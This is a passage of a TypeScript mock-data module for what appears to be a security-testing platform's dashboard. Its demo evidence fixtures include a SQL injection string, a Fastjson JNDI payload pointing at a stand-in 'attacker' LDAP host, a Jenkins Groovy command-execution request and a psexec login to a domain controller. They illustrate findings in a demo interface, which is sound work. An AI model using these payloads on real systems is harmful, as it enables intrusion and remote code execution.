// Mock routes: map (method, path) to the static data in lib/mock/data.
// Unmatched routes always return safe defaults ([] / {} / {ok:true}) so no page ever crashes.
// Only entered via the http() short-circuit in api.ts when NEXT_PUBLIC_MOCK=1.

import {
  classifyCompanyScopeLine,
  companyScopeRuleError,
  isCompanyScopeKind,
  normalizeCompanyScopeValue,
} from "../company-scope";
import type {
  Activity,
  AdminUserSummary,
  ArchiveBatchItem,
  Asset,
  AssetCompletion,
  AssetFacetGroup,
  AssetFacets,
  AssetFamilyDetail,
  AssetFamilySummary,
  AssetHealth,
  AssetOverview,
  AssetProvenance,
  BatchControlItem,
  Company,
  CompanyScopeRule,
  Conversation,
  EvidenceBodyPreview,
  FindingRetest,
  FindingTraffic,
  FindingTrafficBinding,
  IntentAsset,
  ScanNodeCommand,
  ScopeRow,
  Task,
  TaskArchive,
  TaskAssetMutation,
  TaskAssetScopeMutation,
  TaskCategory,
  TaskCategorySource,
  TaskLLMResolution,
  TaskScopeRow,
  TaskTemplate,
  TrafficEvidenceRole,
  TrafficEvidenceSnapshot,
  User,
  UserAuditEvent,
  UserSession,
} from "../types";
import * as D from "./data";
import { classifyMockTaskCategory, MOCK_TASK_CATEGORY_CLASSIFIER_VERSION } from "./task-category";

const delay = (ms = 120) => new Promise((r) => setTimeout(r, ms));

// Requests mutate a runtime copy, never the exported fixtures. This keeps module
// initialization deterministic for tests/HMR while preserving state across mock calls.
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockTasks = structuredClone(D.tasks);

// ── users / sessions / audit (demo accounts) ─────────────────────────────────
const ADMIN_PERMISSIONS = [
  "self",
  "view",
  "operate",
  "approve_task",
  "approve_policy",
  "workspace",
  "system_admin",
  "user_admin",
];

const mockNow = new Date();
const mockDayAgo = new Date(mockNow.getTime() - 24 * 3600 * 1000).toISOString();
const mockWeekAhead = new Date(mockNow.getTime() + 7 * 24 * 3600 * 1000).toISOString();
const mockHoursAgo = (hours: number) => new Date(mockNow.getTime() - hours * 3600 * 1000).toISOString();

const mockUsers: User[] = [
  {
    id: 1,
    username: "admin",
    display_name: "Mock Administrator",
    email: "admin@example.com",
    source: "local",
    is_break_glass: false,
    role: "admin",
    must_change_password: false,
    password_changed_at: mockDayAgo,
    created_at: mockDayAgo,
    updated_at: mockDayAgo,
    last_login_at: mockNow.toISOString(),
  },
  {
    id: 2,
    username: "operator",
    display_name: "Mock Operator",
    email: "operator@example.com",
    source: "local",
    is_break_glass: false,
    role: "operator",
    must_change_password: false,
    password_changed_at: mockDayAgo,
    created_at: mockDayAgo,
    updated_at: mockDayAgo,
    last_login_at: mockDayAgo,
  },
  {
    id: 3,
    username: "former",
    display_name: "Disabled Account",
    email: "",
    source: "local",
    is_break_glass: false,
    role: "operator",
    must_change_password: false,
    created_at: mockDayAgo,
    updated_at: mockDayAgo,
    disabled_at: mockDayAgo,
  },
];

let mockSessions: UserSession[] = [
  {
    id: "mock-session-current",
    user_id: 1,
    created_at: mockNow.toISOString(),
    expires_at: mockWeekAhead,
    last_seen_at: mockNow.toISOString(),
    user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130",
    client_ip: "127.0.0.1",
    current: true,
  },
  {
    id: "mock-session-other",
    user_id: 1,
    created_at: mockDayAgo,
    expires_at: mockWeekAhead,
    last_seen_at: mockDayAgo,
    user_agent: "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) Safari/605",
    client_ip: "10.0.0.12",
  },
];

let mockAudit: UserAuditEvent[] = [
  {
    id: 6,
    occurred_at: mockHoursAgo(0.5),
    actor_id: "anonymous",
    action: "auth.login_failed",
    target: "operator",
    remote_addr: "203.0.113.7",
    after: { reason: "invalid_credentials", user_agent: "Mozilla/5.0 (X11; Linux x86_64) Firefox/128" },
  },
  {
    id: 5,
    occurred_at: mockHoursAgo(2),
    actor_user_id: 2,
    actor_id: "operator",
    action: "auth.login",
    target: "operator",
    remote_addr: "127.0.0.1",
    after: { result: "success", user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130" },
  },
  {
    id: 4,
    occurred_at: mockHoursAgo(6),
    actor_user_id: 2,
    actor_id: "operator",
    action: "auth.logout",
    target: "operator",
    remote_addr: "127.0.0.1",
    after: { result: "success", user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130" },
  },
  {
    id: 3,
    occurred_at: mockDayAgo,
    actor_user_id: 1,
    actor_id: "admin",
    action: "auth.password_change",
    target: "admin",
    remote_addr: "127.0.0.1",
    after: { result: "success", user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130" },
  },
  {
    id: 2,
    occurred_at: mockHoursAgo(30),
    actor_user_id: 1,
    actor_id: "admin",
    action: "user.login",
    target: "admin",
    remote_addr: "127.0.0.1",
  },
  {
    id: 1,
    occurred_at: mockHoursAgo(48),
    actor_user_id: 1,
    actor_id: "admin",
    action: "user.create",
    target: "operator",
    remote_addr: "127.0.0.1",
  },
];

function nextUserId(): number {
  return mockUsers.reduce((max, user) => Math.max(max, user.id), 0) + 1;
}

function mockUserSummary(user: User): AdminUserSummary {
  return {
    ...user,
    active_sessions: mockSessions.filter((session) => session.user_id === user.id && !session.revoked_at).length,
  };
}

function mockTemporaryPassword(): string {
  return `Temp-${Math.random().toString(36).slice(2, 10)}`;
}

export function getMockTargetGatePosture(
  tasks: readonly (Pick<Task, "status" | "target_gate"> & { target_gate_opt_out?: boolean })[],
) {
  let ungated = 0;
  let explicitOptOut = 0;
  for (const task of tasks) {
    if (task.status === "done" || task.status === "failed" || task.status === "timeout") continue;
    if (typeof task.target_gate !== "boolean" || typeof task.target_gate_opt_out !== "boolean") {
      throw new Error("Unknown target gate state in mock task");
    }
    if (!task.target_gate) {
      ungated++;
      if (task.target_gate_opt_out) explicitOptOut++;
    }
  }
  return {
    ungated_unfinished_tasks: ungated,
    explicit_opt_out_tasks: explicitOptOut,
    observed_at: new Date().toISOString(),
  };
}
const mockFindings = structuredClone(D.findings);
const mockLLMRecords = structuredClone(D.llmRecords);
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockRetests: FindingRetest[] = [];
const mockRetestMessages: Record<number, Activity[]> = {};

// ── related traffic evidence (finding traffic) ─────────────────────────────────────────────
// The backend stores request/response snapshots in a separate evidence table; the frontend detail page renders them with FindingTrafficPanel.
// In the demo some findings have preset bindings whose snapshots reference mock captures (data.traffic.exchanges),
// and the rest return empty bindings. Without these routes the detail page would read an empty object and crash the whole page on bindings.length.
const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

// Preset traffic evidence per finding (finding id → bound captures). Requests are chosen to match the finding semantics,
// so the "Related traffic" section of the demo detail page looks realistic.
const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [
    { traffic_id: "x-2", role: "proof", note: "q parameter injection payload; the response echoes the MSSQL error." },
  ],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "Own order id=1001, as a normal baseline." },
    { traffic_id: "x-9", role: "proof", note: "Changing id=1002 reads another user's order without authorization." },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson @type JNDI payload that triggers a callback." },
    { traffic_id: "x-16", role: "verification", note: "A second request confirms command execution landed." },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "The Jenkins Script Console is reachable without authorization." },
    { traffic_id: "x-18", role: "proof", note: "scriptText executes a Groovy command and returns SYSTEM." },
  ],
  "f-17": [{ traffic_id: "x-19", role: "proof", note: "psexec logs into the domain controller DC01 as svc_deploy." }],
};

// The demo uses fixed message bodies to avoid blank Request/Response panes in the detail page.
const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"Chaoyang, Beijing ****","phone":"138****6021"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

// Runtime state: finding id → binding list (add/remove/reorder, in-memory in the demo). Initialized from the seed on first access.
const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const exchange = mockExchangeById.get(trafficId);
  const capturedAt = exchange ? Math.floor(Date.parse(exchange.ts) / 1000) : 0;
  let pathAndQuery = "/";
  try {
    if (exchange) pathAndQuery = new URL(exchange.url).pathname + new URL(exchange.url).search;
  } catch {
    // Fall back to the root path.
  }
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`,
    source_traffic_id: trafficId,
    captured_at: capturedAt,
    url: exchange?.url ?? "",
    method: exchange?.method ?? "GET",
    status: exchange?.status ?? 0,
    content_type: exchange?.content_type ?? "",
    req_head: `${exchange?.method ?? "GET"} ${pathAndQuery} HTTP/1.1\nHost: ${exchange?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${exchange?.status ?? 0}\nContent-Type: ${exchange?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`,
    resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: exchange?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}

function mockTrafficBindings(findingID: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingID]) {
    const seeds = mockFindingTrafficSeeds[findingID] ?? [];
    mockFindingTraffic[findingID] = seeds.map((seed, index) => ({
      id: String(++mockBindingSeq),
      finding_id: findingID,
      snapshot_id: `snap-${seed.traffic_id}`,
      role: seed.role,
      note: seed.note ?? "",
      position: index,
      created_at: new Date(Date.now() - (seeds.length - index) * 1000).toISOString(),
      snapshot: mockBuildSnapshot(seed.traffic_id),
    }));
    mockFindingTrafficVersion[findingID] = 1;
  }
  return mockFindingTraffic[findingID];
}

function mockTrafficSummary(findingID: string): FindingTraffic {
  const bindings = mockTrafficBindings(findingID).map((binding, index) => ({
    ...binding,
    position: index,
    // List/summary endpoints strip the message heads, consistent with the backend trafficSummary.
    snapshot: { ...binding.snapshot, req_head: "", resp_head: "" },
  }));
  const version = mockFindingTrafficVersion[findingID] ?? 1;
  return { finding_id: findingID, version, report_version: version, bindings };
}

function mockTrafficCount(findingID: string): number {
  return mockTrafficBindings(findingID).length;
}

function mockEvidencePreview(text: string): EvidenceBodyPreview {
  return { content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false };
}

function advanceMockRetests() {
  for (const retest of mockRetests) {
    if (retest.status !== "running" || retest.conversation_id == null) continue;
    if (Date.now() - Date.parse(retest.created_at) < 15000) continue;
    retest.status = "completed";
    retest.verdict = "inconclusive";
    retest.summary =
      "The demo environment did not run real verification, so the finding's current status cannot be confirmed.";
    retest.evidence =
      "### Demo record\n\nLinked to the original finding. This environment has no real Agent connected and sent no requests to the target; run the retest in a real deployment.";
    retest.finished_at = new Date().toISOString();
    mockRetestMessages[retest.conversation_id].push({
      seq: 3,
      worker: "retester",
      ts: retest.finished_at,
      kind: "text",
      summary: retest.summary,
      detail: retest.evidence,
    });
  }
}

function stopMockRetest(conversationID: number) {
  for (const retest of mockRetests) {
    if (retest.conversation_id !== conversationID || !["pending", "running"].includes(retest.status)) continue;
    retest.status = "stopped";
    retest.finished_at = new Date().toISOString();
    retest.error = "Demo retest stopped";
  }
}
const mockIntents = structuredClone(D.intents);
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);
type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveID = 1;
const mockTaskAssetIDs = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>();
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetID = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

function mockTaskAssetSourceKey(taskID: string, assetID: number): string {
  return JSON.stringify([taskID, assetID]);
}

function publicMockTaskArchive(archive: MockTaskArchive): TaskArchive {
  const { snapshot: _snapshot, ...item } = archive;
  return structuredClone(item);
}

function mockArchiveTaskID(taskID: string): number {
  const numeric = Number(taskID);
  if (Number.isSafeInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetID(taskID) ?? 0;
}

function mockTaskArchiveBlocker(taskID: string): string | undefined {
  return mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  )?.id;
}

function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker;
  else delete item.archive_blocked_by_task_id;
  return item;
}

function mockArchiveTask(taskID: string): MockTaskArchive {
  const task = mockTasks.find((item) => item.id === taskID);
  if (!task) throw new Error("task not found");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) {
    throw new Error(task.queued ? "A queued task must be paused first" : "A running task must be paused first");
  }
  const existing = mockTaskArchives.find((item) => item.task_id === mockArchiveTaskID(taskID));
  if (existing) throw new Error("task is already in the archive queue");
  const dependent = mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  );
  if (dependent)
    throw new Error(`The task is directly inherited by unarchived task #${dependent.id} and cannot be archived yet`);

  const numericTaskID = mockArchiveTaskID(taskID);
  const assetIDs = mockAssets.filter((asset) => asset.task_ids.includes(numericTaskID)).map((asset) => asset.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const assetID of assetIDs) {
    const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, assetID));
    if (source) assetSources.push([assetID, structuredClone(source)]);
  }
  const findings = mockFindings.filter((finding) => finding.task_id === taskID);
  const llmRecords = mockLLMRecords.filter((record) => record.task_id === taskID);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = new Date().toISOString();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveID++,
    task_id: numericTaskID,
    state: "archive_queued",
    phase: "Waiting to archive",
    progress: 0,
    format_version: 1,
    original_size: 0,
    compressed_size: 0,
    task_name: task.name ?? "",
    task_description: task.description,
    task_goal: task.goal,
    original_status: task.status,
    category_id: task.category_id,
    category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskID).filter((id) => id > 0),
    remaining_timeout_seconds: 0,
    data_counts: {
      assets: assetIDs.length,
      findings: findings.length,
      llm_records: llmRecords.length,
    },
    aggregate_stats: {
      tokens: {
        calls: llmRecords.length,
        input_tokens: tokens.input_tokens,
        output_tokens: tokens.output_tokens,
        cache_read_tokens: tokens.cache_read_tokens,
        cache_write_tokens: tokens.cache_write_tokens,
      },
      findings: findings.reduce<Record<string, number>>((counts, finding) => {
        counts[finding.severity] = (counts[finding.severity] ?? 0) + 1;
        return counts;
      }, {}),
    },
    requested_at: now,
    created_at: now,
    updated_at: now,
    snapshot: { task: structuredClone(task), numericTaskID, assetIDs, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => {
    if (archive.state !== "archive_queued") return;
    archive.state = "archiving";
    archive.phase = "Compressing task data";
    archive.progress = 55;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    archive.state = "ready";
    archive.phase = "Archive complete";
    archive.progress = 100;
    archive.archived_at = new Date().toISOString();
    archive.updated_at = archive.archived_at;
    archive.original_size = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    archive.compressed_size = Math.max(1024, Math.round(archive.original_size * 0.32));
    const index = mockTasks.findIndex((item) => item.id === taskID);
    if (index >= 0) mockTasks.splice(index, 1);
    for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(taskID);
    if (mockActiveTask === taskID) {
      mockActiveTask = mockTasks[0]?.id ?? "";
      for (const item of mockTasks) item.active = item.id === mockActiveTask;
    }
  }, 500);
  return archive;
}

function mockRestoreArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "restore_failed")
    throw new Error("the archive's current state cannot be restored");
  archive.state = "restore_queued";
  archive.phase = "Waiting to restore";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "restore_queued") return;
    archive.state = "restoring";
    archive.phase = "Restoring task data";
    archive.progress = 60;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = structuredClone(archive.snapshot.task);
    restored.active = false;
    restored.queued = false;
    if (!mockTasks.some((task) => task.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIDs.set(restored.id, archive.snapshot.numericTaskID);
    for (const assetID of archive.snapshot.assetIDs) {
      const asset = mockAssets.find((candidate) => candidate.id === assetID);
      if (asset && !asset.task_ids.includes(archive.snapshot.numericTaskID)) {
        asset.task_ids.push(archive.snapshot.numericTaskID);
      }
    }
    for (const [assetID, source] of archive.snapshot.assetSources) setMockTaskAssetSource(restored.id, assetID, source);
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
    sortMockTasks();
  }, 500);
}

function mockDeleteArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "delete_failed")
    throw new Error("the archive's current state does not allow permanent deletion");
  const dependent = mockTaskArchives.find(
    (candidate) => candidate.id !== archive.id && candidate.source_task_ids.includes(archive.task_id),
  );
  if (dependent)
    throw new Error(`The archive is still depended on by task #${dependent.task_id} and cannot be permanently deleted`);
  archive.state = "delete_queued";
  archive.phase = "Waiting for permanent deletion";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "delete_queued") return;
    archive.state = "deleting";
    archive.phase = "Deleting archive package";
    archive.progress = 70;
  }, 100);
  setTimeout(() => {
    const index = mockTaskArchives.indexOf(archive);
    if (index >= 0) mockTaskArchives.splice(index, 1);
  }, 450);
}

function setMockTaskAssetSource(taskID: string, assetID: number, source: MockTaskAssetSource) {
  mockTaskAssetSources.set(mockTaskAssetSourceKey(taskID, assetID), source);
}

function mockAssetForTask(taskID: string, asset: Asset): Asset {
  const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, asset.id));
  return source ? { ...asset, ...source } : asset;
}

function deleteMockTaskAssetSources(taskID: string, assetID?: number) {
  if (assetID !== undefined) {
    mockTaskAssetSources.delete(mockTaskAssetSourceKey(taskID, assetID));
    return;
  }
  for (const key of mockTaskAssetSources.keys()) {
    const [linkedTaskID] = JSON.parse(key) as [string, number];
    if (linkedTaskID === taskID) mockTaskAssetSources.delete(key);
  }
}

function mockTaskAssetID(taskID: string): number | undefined {
  const numeric = Number(taskID);
  if (Number.isInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetIDs.get(taskID);
}

function mockAssetCounts(taskID?: string | null, companyID = 0): Record<string, number> {
  const numericTaskID = taskID ? mockTaskAssetID(taskID) : undefined;
  return mockAssets.reduce<Record<string, number>>((counts, asset) => {
    if (taskID && (numericTaskID === undefined || !asset.task_ids.includes(numericTaskID))) return counts;
    if (companyID > 0 && asset.company_id !== companyID) return counts;
    counts[asset.type] = (counts[asset.type] ?? 0) + 1;
    return counts;
  }, {});
}

function mockAssetRootDomain(asset: Asset): string {
  if (asset.root_domain) return asset.root_domain.toLowerCase();
  let host = asset.domain ?? "";
  if (!host && asset.url) {
    try {
      host = new URL(asset.url).hostname;
    } catch {
      host = "";
    }
  }
  if (!host) return "";
  if (/^\d{1,3}(\.\d{1,3}){3}$/.test(host) || host.includes(":")) return "";
  const labels = host.toLowerCase().split(".").filter(Boolean);
  if (labels.length <= 2) return labels.join(".");
  return labels.slice(-2).join(".");
}

function mockAssetFamilyIPs(assets: Asset[]): Set<string> {
  const ips = new Set<string>();
  for (const asset of assets) {
    if (asset.ip) ips.add(asset.ip);
    const records = Array.isArray(asset.record_value)
      ? asset.record_value
      : asset.record_value
        ? [asset.record_value]
        : [];
    for (const value of records) if (/^\d{1,3}(\.\d{1,3}){3}$/.test(value)) ips.add(value);
  }
  return ips;
}

function mockAssetFamilyGroups(companyID: number, unassignedOnly: boolean): Map<string, Asset[]> {
  const scoped = mockAssets.filter((asset) => {
    if (companyID > 0 && asset.company_id !== companyID) return false;
    if (unassignedOnly && asset.company_id != null) return false;
    return asset.quality !== "suspicious";
  });
  const groups = new Map<string, Asset[]>();
  for (const asset of scoped) {
    const root = mockAssetRootDomain(asset);
    if (!root) continue;
    const list = groups.get(root) ?? [];
    list.push(asset);
    groups.set(root, list);
  }
  for (const [root, list] of groups) {
    const ips = mockAssetFamilyIPs(list);
    for (const asset of scoped) {
      if (!asset.ip) continue;
      const inherited = !mockAssetRootDomain(asset);
      if (asset.type !== "ip" && !inherited) continue;
      if (!ips.has(asset.ip) && !(asset.bound_domains ?? []).some((domain) => domain.toLowerCase() === root)) continue;
      if (!list.some((candidate) => candidate.id === asset.id)) list.push(asset);
    }
  }
  return groups;
}

function mockAssetFamilySummary(root: string, assets: Asset[]): AssetFamilySummary {
  const counts: Record<string, number> = {};
  const sources = new Set<AssetFamilySummary["sources"][number]>();
  let lastSeen = "";
  for (const asset of assets) {
    counts[asset.type] = (counts[asset.type] ?? 0) + 1;
    sources.add(asset.source_kind);
    if (asset.last_seen && asset.last_seen > lastSeen) lastSeen = asset.last_seen;
  }
  return {
    root_domain: root,
    root_domain_count: counts.root_domain ?? 0,
    subdomain_count: counts.subdomain ?? 0,
    service_count: counts.service ?? 0,
    endpoint_count: counts.endpoint ?? 0,
    ip_count: counts.ip ?? 0,
    total:
      (counts.root_domain ?? 0) +
      (counts.subdomain ?? 0) +
      (counts.service ?? 0) +
      (counts.endpoint ?? 0) +
      (counts.app ?? 0),
    sources: [...sources],
    last_seen: lastSeen,
  };
}

function mockFofaQueryItems(query: string): typeof D.fofaRunItems {
  const normalized = query.toLowerCase();
  if (!normalized.includes("acme.com")) return D.fofaRunItems;
  const hosts: Array<[string, string, string, number, string, string]> = [
    ["https://www.acme.com", "www.acme.com", "203.0.113.10", 443, "Acme Corp — Official Website", "nginx"],
    ["https://admin.acme.com", "admin.acme.com", "203.0.113.10", 443, "Acme Admin Login", "nginx"],
    ["https://api.acme.com", "api.acme.com", "203.0.113.11", 443, "", "Kong"],
    ["https://shop.acme.com", "shop.acme.com", "203.0.113.12", 443, "Acme Shop", "Cloudflare"],
    ["https://vpn.acme.com", "vpn.acme.com", "198.51.100.20", 443, "Acme VPN Portal", "Cisco ASA"],
    ["https://support.acme.com", "support.acme.com", "203.0.113.13", 443, "Acme Support", "nginx"],
  ];
  return hosts.map(([host, domain, ip, port, title, server], index) => ({
    id: 700 + index,
    run_id: 504,
    ordinal: index + 1,
    external_id: `fofa:${host}`,
    host,
    domain,
    ip,
    port,
    protocol: "https",
    title,
    server,
    observed_at: "2026-12-09T06:30:00Z",
    raw: { host, domain: "acme.com", title, server },
    imported: false,
    created_at: "2026-12-09T06:30:00Z",
  }));
}

function mockAssetFacets(type: string, companyID: number, limit: number): AssetFacets {
  const groups = new Map<string, Map<string, number>>();
  const bump = (key: string, value: string | undefined) => {
    if (!value || value.includes('"')) return;
    const values = groups.get(key) ?? new Map<string, number>();
    values.set(value, (values.get(value) ?? 0) + 1);
    groups.set(key, values);
  };
  for (const asset of mockAssets) {
    if (type && asset.type !== type) continue;
    if (companyID > 0 && asset.company_id !== companyID) continue;
    for (const tech of asset.technologies ?? []) bump("technology", tech);
    bump("c_segment", asset.c_segment);
    if (asset.port) bump("port", String(asset.port));
    if (asset.status_code) bump("status_code", String(asset.status_code));
    bump("service_name", asset.service_name);
    bump("service_type", asset.service_type);
    bump("record_type", asset.record_type);
    bump("method", asset.method);
    bump("category", asset.category);
    bump("icp", asset.icp);
    bump("app_icp", asset.app_icp);
    bump("source_kind", asset.source_kind);
  }
  const order = [
    "technology",
    "c_segment",
    "port",
    "status_code",
    "service_name",
    "service_type",
    "record_type",
    "method",
    "category",
    "icp",
    "app_icp",
    "source_kind",
  ];
  const out: AssetFacetGroup[] = [];
  for (const key of order) {
    const values = groups.get(key);
    if (!values) continue;
    out.push({
      key,
      values: [...values.entries()]
        .sort((a, b) => b[1] - a[1] || a[0].localeCompare(b[0]))
        .slice(0, Math.max(1, Math.min(50, limit)))
        .map(([value, count]) => ({ value, count })),
    });
  }
  return { groups: out };
}

function mockAssetCompletion(asset: Asset): AssetCompletion {
  const hasURL = /^https?:\/\//i.test(asset.url ?? "");
  const dnsEligible = ["root_domain", "subdomain", "service", "endpoint"].includes(asset.type);
  const dnsDone =
    asset.type === "root_domain" || asset.type === "subdomain"
      ? (asset.record_value?.length ?? 0) > 0
      : Boolean(asset.ip);
  const dns: AssetCompletion["dns"] = !dnsEligible
    ? { state: "skipped", reason: "no_domain", attempts: 0 }
    : dnsDone
      ? { state: "done", attempts: 1 }
      : { state: "pending", attempts: 0 };
  const http: AssetCompletion["http"] = !hasURL
    ? { state: "skipped", reason: "no_url", attempts: 0 }
    : asset.status_code != null
      ? { state: "done", attempts: 1 }
      : (asset.task_ids?.length ?? 0) === 0
        ? { state: "skipped", reason: "no_task", attempts: 0 }
        : { state: "pending", attempts: 0 };
  const screenshot: AssetCompletion["screenshot"] =
    asset.type !== "service" || !hasURL
      ? { state: "skipped", reason: "no_url", attempts: 0 }
      : asset.screenshot_artifact_id
        ? { state: "done", attempts: 1 }
        : { state: "pending", reason: "awaiting_capture", attempts: 0 };
  return { dns, http, screenshot };
}

function mockAssetProvenance(asset: Asset): AssetProvenance[] {
  const secondary = asset.source_kind === "fofa" ? "agent" : "fofa";
  const engineFor = (kind: AssetProvenance["source_kind"]): string => {
    if (kind === "scan") return "httpx";
    if (kind === "agent") return "agent";
    return "";
  };
  const item = (
    id: number,
    sourceKind: AssetProvenance["source_kind"],
    ref: string,
    engine: string,
    confidence: string,
  ): AssetProvenance => ({
    id,
    asset_id: asset.id,
    source_kind: sourceKind,
    source_ref: ref,
    engine,
    retrieved_at: asset.last_seen,
    source_observed_at: asset.last_seen,
    confidence,
  });
  const items = [
    item(asset.id * 10 + 1, asset.source_kind, asset.source_ref ?? "", engineFor(asset.source_kind), "observed"),
  ];
  if (asset.source_count > 1) {
    items.push(
      item(
        asset.id * 10 + 2,
        secondary,
        secondary === "agent" ? `task:${asset.task_ids[0] ?? 1}` : `fofa:query:${asset.domain ?? asset.ip ?? "asset"}`,
        engineFor(secondary),
        secondary === "fofa" ? "indexed" : "observed",
      ),
    );
  }
  return items;
}

function mockAssetMatchesDSL(asset: Asset, dsl: string): boolean {
  const haystack = JSON.stringify(asset).toLowerCase();
  return dsl.split(/\s+AND\s+/i).every((group) =>
    group
      .trim()
      .replace(/^\(([\s\S]*)\)$/, "$1")
      .split(/\s+OR\s+/i)
      .some((part) => {
        const query = part
          .replaceAll(/[()"]/g, " ")
          .replaceAll(/\b[a-z_][a-z0-9_]*(?:==|!=|>=|<=|=|>|<)/gi, " ")
          .trim()
          .toLowerCase();
        return !query || query.split(/\s+/).every((term) => haystack.includes(term));
      }),
  );
}

// mockFilterFindings applies the findings page's common filters (severity/status/type/task/keyword); asset
// subtree filtering goes through mockApplyAssetScope — the same division of labor as the backend FindingFilter.where().
function mockFilterFindings(q: URLSearchParams): (typeof mockFindings)[number][] {
  let list = mockFindings.filter((finding) => mockFindingMatchesQuery(finding, q.get("q")));
  const severity = q.get("severity");
  const status = q.get("status");
  const vulnclass = q.get("vulnclass");
  const taskID = q.get("task_id");
  if (severity) list = list.filter((finding) => finding.severity === severity);
  if (status) list = list.filter((finding) => finding.status === status);
  const reportState = q.get("report_state");
  if (reportState) list = list.filter((finding) => (finding.report_state ?? "none") === reportState);
  if (vulnclass) list = list.filter((finding) => finding.vulnclass === vulnclass);
